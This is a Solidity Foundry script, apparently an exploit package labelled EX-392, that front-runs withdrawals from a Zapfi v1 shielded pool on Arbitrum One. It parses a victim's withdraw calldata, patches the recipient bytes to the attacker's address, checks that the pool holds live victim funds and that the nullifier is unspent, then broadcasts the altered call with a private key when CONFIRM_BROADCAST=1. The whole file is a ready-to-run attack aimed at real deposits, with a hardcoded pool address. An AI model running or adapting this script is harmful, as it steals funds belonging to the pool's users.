// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// Minimal cheatcode interface (no vendored forge-std needed).
interface Vm {
    function envString(string calldata) external returns (string memory);
    function envUint(string calldata) external returns (uint256);
    function envOr(string calldata, uint256) external returns (uint256);
    function parseBytes(string calldata) external pure returns (bytes memory);
    function parseAddress(string calldata) external pure returns (address);
    function addr(uint256) external returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface IShieldedPool {
    function isEmergencyMode() external view returns (bool);
    function isWithdrawalsEnabled() external view returns (bool);
    function isSpent(bytes32) external view returns (bool);
    function token() external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

/// @title Zapfi v1 recipient-unbound withdrawal front-run package (EX-392)
/// @notice DRY-RUN by default. Broadcast happens ONLY when CONFIRM_BROADCAST=1,
///         and the private key is read exclusively from the PRIVATE_KEY env var.
contract FrontRunWithdraw {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    event log_named_string(string key, string val);
    event log_named_address(string key, address val);
    event log_named_uint(string key, uint256 val);

    // Historical proof fixture pool: Arbitrum One v1 USDT pool.
    // For any future live victim withdrawal, set POOL and VICTIM_CALLDATA env vars.
    address constant DEFAULT_POOL = 0xB3bE18D9264C0F51c1aed3f8823387f3F2Eb15d1;

    function _patchRecipient(bytes memory data, address newRecipient) internal pure returns (bytes memory) {
        require(data.length >= 420, "calldata too short");
        // selector(4) + proof[8](256) + root(32) + nullifier(32) + blinding(32) + outCommit2(32) = 388
        uint256 start = 388 + 12;
        uint160 a = uint160(newRecipient);
        for (uint256 i = 0; i < 20; i++) {
            data[start + i] = bytes1(uint8(a >> (8 * (19 - i))));
        }
        return data;
    }

    function _word(bytes memory data, uint256 offset) internal pure returns (bytes32 w) {
        require(data.length >= offset + 32, "word out of bounds");
        assembly { w := mload(add(add(data, 32), offset)) }
    }

    function run() external {
        require(block.chainid == 42161, "ABORT: chainId must be Arbitrum One (42161)");
        uint256 confirm = vm.envOr("CONFIRM_BROADCAST", uint256(0));
        address pool = DEFAULT_POOL;
        try vm.envString("POOL") returns (string memory poolStr) {
            if (bytes(poolStr).length > 0) pool = vm.parseAddress(poolStr);
        } catch {}

        bytes memory data = vm.parseBytes(vm.envString("VICTIM_CALLDATA"));
        address recipient;
        uint256 pk;
        if (confirm == 1) {
            pk = vm.envUint("PRIVATE_KEY"); // env only; never logged
            recipient = vm.addr(pk);
        } else {
            recipient = vm.parseAddress(vm.envString("RECIPIENT"));
        }

        // ---- Preflight reads (abort on any failed condition) ----
        require(pool.code.length > 0, "ABORT: pool has no code");
        require(!IShieldedPool(pool).isEmergencyMode(), "ABORT: pool emergencyMode=true");
        require(IShieldedPool(pool).isWithdrawalsEnabled(), "ABORT: withdrawals disabled");

        uint256 poolBalance;
        try IShieldedPool(pool).token() returns (address token) {
            poolBalance = IERC20(token).balanceOf(pool);
            emit log_named_address("token", token);
        } catch {
            poolBalance = pool.balance;
        }
        emit log_named_address("pool", pool);
        emit log_named_address("recipient", recipient);
        emit log_named_uint("pool_balance_before", poolBalance);
        require(poolBalance > 0, "ABORT: pool has zero extractable balance (no live victim funds)");

        // Layout of withdraw/withdrawWithChange ABI: selector + 16 words.
        // word index 9 after selector = nullifier; last word = amount.
        require(data.length == 4 + 16 * 32, "ABORT: expected withdraw/withdrawWithChange calldata (16 words)");
        bytes32 nullifier = _word(data, 4 + 9 * 32);
        require(!IShieldedPool(pool).isSpent(nullifier), "ABORT: nullifier already spent");
        uint256 amount = uint256(_word(data, 4 + 15 * 32));
        require(poolBalance >= amount, "ABORT: pool balance below withdrawal amount");
        emit log_named_uint("withdraw_amount", amount);

        bytes memory patched = _patchRecipient(data, recipient);

        if (confirm == 1) {
            emit log_named_string("mode", "BROADCAST");
            vm.startBroadcast(pk);
            (bool ok, bytes memory ret) = pool.call(patched);
            vm.stopBroadcast();
            if (!ok) {
                assembly { revert(add(ret, 32), mload(ret)) }
            }
        } else {
            emit log_named_string("mode", "DRY-RUN (local simulation; no broadcast)");
            (bool ok, bytes memory ret) = pool.call(patched);
            if (!ok) {
                assembly { revert(add(ret, 32), mload(ret)) }
            }
            emit log_named_address("attacker_recipient", recipient);
        }
    }
}
